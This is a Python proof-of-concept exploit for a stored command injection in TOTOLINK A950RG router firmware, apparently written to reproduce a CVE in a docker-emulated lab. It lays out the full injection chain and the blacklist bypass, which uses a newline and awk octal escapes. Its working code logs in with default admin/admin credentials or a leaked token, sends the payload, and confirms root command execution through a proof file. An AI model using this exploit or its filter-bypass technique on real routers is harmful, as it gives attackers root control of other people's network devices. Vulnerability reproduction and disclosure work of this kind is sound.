#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-116506 -- TOTOLINK A950RG stored command injection:
web handler -> MIB -> bin/sysconf -> system() (HTTP, authenticated).

Target: TOTOLINK A950RG V4.1.2cu.5268_B20221104
Component:
  producer  lib/cste_modules/system.so  setNTPCfg  @0x4370
  consumer  bin/sysconf                 ntp handler @0x422E3C
Reachable through the stock lighttpd -> cstecgi.cgi -> cs_broker ->
cste_sub -> module handler path.

The chain (all static addresses verified against the firmware binaries)
-------------------------------------------------------------------------
1. HTTP POST /cgi-bin/cstecgi.cgi
       {"topicurl":"setting/setNTPCfg",
        "ntpClientEnabled":"ON","ntpServerIp":"<payload>","tz":"UTC",
        "token":"<32hex>"}
2. system.so setNTPCfg @0x4370:
     websGetVar(req,"tz",...)              @0x43C4  (str gp+0x62F0)
     websGetVar(req,"ntpServerIp",...)     @0x43E4  (str gp+0x62F4)
     websGetVar(req,"ntpClientEnabled",.)  @0x4404  (str gp+0x6300)
     strcmp(ntpClientEnabled, "ON")        @0x4420  (str gp+0x6314)
       == 0:
         apmib_get(0x1B5B, &hostflag)      @0x4438  (NTP_HOSTFLAG)
         apmib_set(0x1B5A, ntpServerIp)    @0x444C  (NTP_SERVER_URL, type 2,
                                                     size 0x63 = 99 bytes)
         apmib_set(0x97, 1)                @0x4470  (NTP_ENABLED)
         apmib_set(0x99, tz)               @0x4484  (NTP_TIMEZONE)
         apmib_update_web(4)               @0x4494
         set_timeZone(...)                 @0x44A4
         system("sysconf ntp")             @0x44BC  (str gp+0x6318)
   NO validation of ntpServerIp at the web layer.
3. bin/sysconf main dispatch:
     strcmp(argv[1], "ntp")                @0x402E08
     -> handler 0x422E3C                   @0x402E18
4. bin/sysconf ntp handler @0x422E3C:
     apmib_get(0x97, &enabled)             @0x422EA0
       enabled != 1 -> return             @0x422F04
     apmib_get(0x98, &server_id)           @0x422F2C
       server_id == 0:
         apmib_get(0x1B5A, buf)            @0x422F44  <-- the stored string
         if buf[0] == 0: "pool.ntp.org"
         helper 0x41CC98(dst, buf)         @0x422F6C  (splits on '*' and
                                          prefixes " -h ": returns " -h <s>")
     validator 0x422D38(buf)               @0x422FA4
       rejects ONLY: ';' ".sh" "iptables" "telnetd" '&' '|' '`' '$' '/'
                     "''" '>'
       (a blacklist -- newline, spaces, quotes, backslash, parens pass)
     sprintf(buf2, "ntp_inet -x %s", buf)  @0x422FC0  (fmt 0x42F818)
     system(buf2)                          @0x422FC8  <-- SINK
5. Because the validator blocks '>' and '/' literally, the payload cannot
   use shell redirection or absolute paths as-is.  It uses a newline (not
   filtered) to start a second command (busybox `awk`, present in /bin),
   and octal escapes inside the awk string literal for '/', '>' and ';'
   (busybox awk turns \057 -> '/', \076 -> '>', \073 -> ';').

   Effective shell command line (after system()):
       ntp_inet -x  -h
       awk 'BEGIN{system("cd \057web_cste
       echo <nonce>\076cve116506
       ls -ln\076\076cve116506")}'

   The awk `system()` string becomes:
       cd /web_cste
       echo <nonce>>cve116506
       ls -ln>>cve116506
   i.e. /web_cste/cve116506 is created and the busybox `ls -ln` listing is
   appended to it.  The listing shows the file owner/group columns as 0 0
   (uid 0 = root, the uid of cste_sub/sysconf).  The file is inside
   lighttpd's document root, so it is also readable via HTTP GET.

   NOTES on the environment:
     - /bin/busybox in this firmware is 1.13.4 and has NO `id` applet
       ("id: applet not found"), which is why uid proof comes from `ls -ln`.
     - NTP_SERVER_URL is 99 bytes (98 chars + NUL).  The payload is built to
       fit (92 bytes with an 8-hex nonce) and the length is asserted.
     - The chroot has no procfs, so /proc/self/status is unavailable.

This PoC:
  [0] waits for the session (loginAuth admin/admin -> /fw/var/tmp/cookie_key)
  [1] control: benign ntpServerIp "pool.ntp.org" (no metacharacters) ->
      success=true and the proof file must NOT appear
  [2] injection: payload with newline + awk escapes in ntpServerIp
  [3] bounded wait for /fw/web_cste/cve116506; reads it via docker exec
      and via raw-socket HTTP GET /cve116506; verifies the nonce and the
      kernel-recorded `0 0` owner in the ls -ln line / ls -ln columns

Usage:
    python3 poc/cve_2026_116506.py --target 127.0.0.1:18105 \
        --container a950rg-116506

Exit code 0 only on PASS.  Last line of stdout is always
    REPRO_VERDICT: PASS|FAIL <evidence>
"""
import argparse
import json
import os
import re
import secrets
import socket
import subprocess
import sys
import time

CGI_PATH = "/cgi-bin/cstecgi.cgi"
PROOF_NAME = "cve116506"
PROOF_CHROOT = "/web_cste/" + PROOF_NAME
PROOF_HOST = "/fw" + PROOF_CHROOT

# NTP_SERVER_URL MIB entry: libapmib.so mib_table -> id 0x1b5a, type 2 (string),
# size 0x63 (99 bytes incl. NUL).  Verified dynamically: 98 chars survive.
MIB_STRING_MAX = 98


def parse_target(target, default_port=18105):
    host, port = target, default_port
    if "://" in host:
        host = host.split("://", 1)[1]
    if ":" in host and not host.startswith("["):
        h, p = host.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    return host, port


def http_post(host, port, body, path=CGI_PATH, timeout=10.0):
    if isinstance(body, str):
        body = body.encode("latin1")
    req = (b"POST " + path.encode() + b" HTTP/1.0\r\n"
           b"Host: " + host.encode() + b"\r\n"
           b"Content-Type: text/plain\r\n"
           b"Connection: close\r\n"
           b"Content-Length: " + str(len(body)).encode() + b"\r\n"
           b"\r\n" + body)
    s = socket.create_connection((host, port), timeout)
    s.settimeout(timeout)
    try:
        s.sendall(req)
        data = b""
        while True:
            try:
                c = s.recv(65536)
            except socket.timeout:
                break
            if not c:
                break
            data += c
    finally:
        s.close()
    return data


def http_get(host, port, path, timeout=10.0):
    req = (b"GET " + path.encode() + b" HTTP/1.0\r\n"
           b"Host: " + host.encode() + b"\r\n"
           b"Connection: close\r\n\r\n")
    s = socket.create_connection((host, port), timeout)
    s.settimeout(timeout)
    try:
        s.sendall(req)
        data = b""
        while True:
            try:
                c = s.recv(65536)
            except socket.timeout:
                break
            if not c:
                break
            data += c
    finally:
        s.close()
    return data


def split_http(data):
    head, _, body = data.partition(b"\r\n\r\n")
    status = head.split(b"\r\n", 1)[0].decode("latin1") if head else "<no response>"
    return status, body


def dexec(container, cmd, timeout=30):
    r = subprocess.run(["docker", "exec", container, "sh", "-c", cmd],
                       capture_output=True, timeout=timeout)
    return (r.returncode, r.stdout.decode("latin1", "replace"),
            r.stderr.decode("latin1", "replace"))


def host_file_exists(container, path):
    rc, _, _ = dexec(container, "test -f %s" % path)
    return rc == 0


def wait_for_file(container, path, max_wait, poll=0.2):
    t0 = time.time()
    deadline = t0 + max_wait
    while time.time() < deadline:
        if host_file_exists(container, path):
            return True, time.time() - t0
        time.sleep(poll)
    return host_file_exists(container, path), time.time() - t0


def build_payload(nonce):
    """Build the ntpServerIp payload.

    The value stored in MIB 0x1b5a goes through sysconf's weak blacklist
    (no ';' '/' '>' '&' '|' '$' '`' ".sh" etc.), so shell metacharacters are
    expressed as octal escapes inside an awk string literal and the statement
    separator is the literal newline after the leading "x".

    After 0x41CC98 prepends " -h " and sprintf("ntp_inet -x %s") the shell
    receives:

        ntp_inet -x  -h
        awk 'BEGIN{system("cd \\057web_cste\\073echo <nonce>\\076cve116506\\073ls -ln\\076\\076cve116506")}'

    busybox awk turns the octal escapes into the command
        cd /web_cste;echo <nonce>>cve116506;ls -ln>>cve116506
    so /web_cste/cve116506 is created with the nonce followed by the
    busybox `ls -ln` listing of the directory.  The listing shows the
    file's owner/group as 0 0 (uid 0 = root = cste_sub/sysconf's uid).
    The file is inside lighttpd's document root, so it is also readable
    via HTTP GET.

    Length budget: NTP_SERVER_URL holds 98 chars + NUL (99 bytes).  With
    an 8-hex nonce this payload is exactly 97 bytes (asserted in main()).
    """
    return ("x\nawk 'BEGIN{system(\"cd \\057web_cste\\073echo %s\\076%s"
            "\\073ls -ln\\076\\076%s\")}'"
            % (nonce, PROOF_NAME, PROOF_NAME))


def wait_login(host, port, container, timeout=15.0, req_timeout=8.0):
    """loginAuth admin/admin -> /fw/var/tmp/cookie_key; fall back to the
    getLanguageCfg token leak if needed."""
    t0 = time.time()
    while time.time() - t0 < timeout:
        out = http_post(host, port,
                        b'{"topicurl":"setting/loginAuth","password":"admin"}',
                        timeout=req_timeout)
        if b"jump_page" in out:
            rc, key, _ = dexec(container, "cat /fw/var/tmp/cookie_key 2>/dev/null")
            tok = key.strip()
            if tok:
                return tok
        # fallback: unauthenticated getLanguageCfg returns the live token
        out = http_post(host, port,
                        b'{"topicurl":"setting/getLanguageCfg"}',
                        timeout=req_timeout)
        m = re.search(rb'"token":\s*"([0-9a-fA-F]{32})"', out)
        if m:
            return m.group(1).decode()
        time.sleep(0.25)
    return ""


def main():
    ap = argparse.ArgumentParser(
        description="CVE-2026-116506 TOTOLINK A950RG stored command injection "
                    "(setNTPCfg -> MIB 0x1b5a -> sysconf ntp -> system)")
    ap.add_argument("--target", default="127.0.0.1:18105",
                    help="host:port of the lighttpd exposing /cgi-bin/cstecgi.cgi")
    ap.add_argument("--container", default="a950rg-116506",
                    help="docker container name (needed for the proof file)")
    ap.add_argument("--timeout", type=float, default=10.0,
                    help="socket timeout for each HTTP request")
    ap.add_argument("--max-wait", type=float, default=8.0,
                    help="bounded wait for the proof file after the injection")
    ap.add_argument("--control-wait", type=float, default=3.0,
                    help="bounded wait during the benign control run")
    args = ap.parse_args()

    host, port = parse_target(args.target)
    ev = []
    ok = False

    rc, _, _ = dexec(args.container, "true")
    if rc != 0:
        print("[!] cannot docker exec into %s -- the proof file is not "
              "observable, PASS impossible" % args.container)
        print("REPRO_VERDICT: FAIL container %s not accessible" % args.container)
        return 1

    # clean any proof file left by an earlier run
    dexec(args.container, "rm -f %s" % PROOF_HOST)

    # ---- [0] session ---------------------------------------------------
    print("[0] session: setting/loginAuth admin/admin -> /fw/var/tmp/cookie_key")
    tok = wait_login(host, port, args.container, timeout=15.0,
                     req_timeout=args.timeout)
    if not tok:
        print("    login failed; could not obtain a session token")
        print("REPRO_VERDICT: FAIL login failed (no session token)")
        return 1
    print("    session token: %s" % tok)
    ev.append("token=%s.." % tok[:8])

    # ---- [1] control: benign ntpServerIp ------------------------------
    benign = "pool.ntp.org"
    ctrl_req = json.dumps({"topicurl": "setting/setNTPCfg",
                           "tz": "UTC",
                           "ntpServerIp": benign,
                           "ntpClientEnabled": "ON",
                           "token": tok})
    print("[1] control: benign ntpServerIp=%r (no metacharacters)" % benign)
    ctrl_out = http_post(host, port, ctrl_req, timeout=args.timeout)
    st_c, body_c = split_http(ctrl_out)
    print("    HTTP: %s | body: %r" % (st_c, body_c[:160]))
    c_found, c_dt = wait_for_file(args.container, PROOF_HOST, args.control_wait)
    print("    bounded wait %.1fs -> proof file present: %s" % (c_dt, c_found))
    control_ok = (not c_found) and b"success" in body_c
    ev.append("control_benign=%s" % ("no-proof" if control_ok else "UNEXPECTED-PROOF"))

    # ---- [2] injection via ntpServerIp --------------------------------
    nonce = secrets.token_hex(4)          # 8 hex chars -> payload 92 bytes
    payload = build_payload(nonce)
    if len(payload) > MIB_STRING_MAX:
        print("    payload %d bytes exceeds NTP_SERVER_URL max %d"
              % (len(payload), MIB_STRING_MAX))
        print("REPRO_VERDICT: FAIL payload too long")
        return 1
    print("[2] injection: ntpServerIp (%d bytes <= %d chars of MIB 0x1b5a):"
          % (len(payload), MIB_STRING_MAX))
    print("    %r" % payload)
    for line in payload.split("\n"):
        print("    | %s" % line)
    inj_req = json.dumps({"topicurl": "setting/setNTPCfg",
                          "tz": "UTC",
                          "ntpServerIp": payload,
                          "ntpClientEnabled": "ON",
                          "token": tok})
    inj_out = http_post(host, port, inj_req, timeout=args.timeout)
    st_i, body_i = split_http(inj_out)
    print("    HTTP: %s | body: %r" % (st_i, body_i[:160]))
    ev.append("http=%s" % st_i)

    # ---- [3] bounded wait + proof -------------------------------------
    found, dt = wait_for_file(args.container, PROOF_HOST, args.max_wait)
    print("[3] bounded wait %.1fs -> %s exists: %s" % (dt, PROOF_HOST, found))
    ev.append("proof_wait=%.1fs" % dt)

    proof_ok = False
    owner_ok = False
    http_proof_ok = False
    proof = ""
    if found:
        rc, proof, _ = dexec(args.container, "cat %s" % PROOF_HOST)
        print("    proof file content (first 3 lines + target line):")
        lines = proof.splitlines()
        for ln in lines[:3]:
            print("      | %s" % ln)
        target_lines = [ln for ln in lines
                        if re.match(r"^-rw", ln) and ln.rstrip().endswith(PROOF_NAME)]
        for ln in target_lines:
            print("      | %s   <-- target line" % ln)
        rc, ls, _ = dexec(args.container, "ls -ln %s" % PROOF_HOST)
        print("    ls -ln %s: %s" % (PROOF_HOST, ls.strip()))
        # ls -ln columns: perms links uid gid size date time name
        parts = ls.split()
        owner_ok = len(parts) >= 4 and parts[2] == "0" and parts[3] == "0"
        # the ls -ln line appended by the injected command must show 0 0
        ls_line_ok = bool(re.search(
            r"^-rw\S*\s+\d+\s+0\s+0\s+\d+\s+.*\s%s$" % re.escape(PROOF_NAME),
            proof, re.M))
        if not target_lines:
            ls_line_ok = False
        print("    proof contains nonce=%r: %s | ls-line owner 0 0: %s"
              % (nonce, nonce in proof, ls_line_ok))

        # raw-socket HTTP GET of the proof (lighttpd document root)
        try:
            raw = http_get(host, port, "/" + PROOF_NAME, timeout=args.timeout)
            hst, hbody = split_http(raw)
            htxt = hbody.decode("latin1", "replace")
            print("    HTTP GET /%s -> %s | %d bytes | nonce in body: %s"
                  % (PROOF_NAME, hst, len(hbody), nonce in htxt))
            http_proof_ok = ("200" in hst and nonce in htxt
                             and re.search(r"^-rw\S*\s+\d+\s+0\s+0\s+\d+\s+.*\s%s$"
                                           % re.escape(PROOF_NAME),
                                           htxt, re.M) is not None)
        except OSError as e:
            print("    HTTP GET failed: %s" % e)

        proof_ok = (nonce in proof and ls_line_ok)
        ev.append("nonce=%s" % nonce)
        ev.append("owner0=%s" % ("yes" if (owner_ok and ls_line_ok) else "no"))
        ev.append("http_get=%s" % ("yes" if http_proof_ok else "no"))

    # ---- verdict ------------------------------------------------------
    ok = bool(control_ok and found and proof_ok and owner_ok and http_proof_ok)
    if ok:
        print("REPRO_VERDICT: PASS authenticated setting/setNTPCfg stored the "
              "payload in MIB 0x1b5a (NTP_SERVER_URL); bin/sysconf ntp "
              "interpolated it into the shell command and system() ran a "
              "second command as uid=0 in the chroot: /web_cste/%s contains "
              "nonce=%s and a `ls -ln` line with owner 0 0 (root); the same "
              "bytes were served by HTTP GET /%s; benign control created no "
              "file (%s)"
              % (PROOF_NAME, nonce, PROOF_NAME, "; ".join(ev)))
    else:
        print("REPRO_VERDICT: FAIL command execution not confirmed "
              "(found=%s proof_ok=%s control_ok=%s; %s)"
              % (found, proof_ok, control_ok, "; ".join(ev)))
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
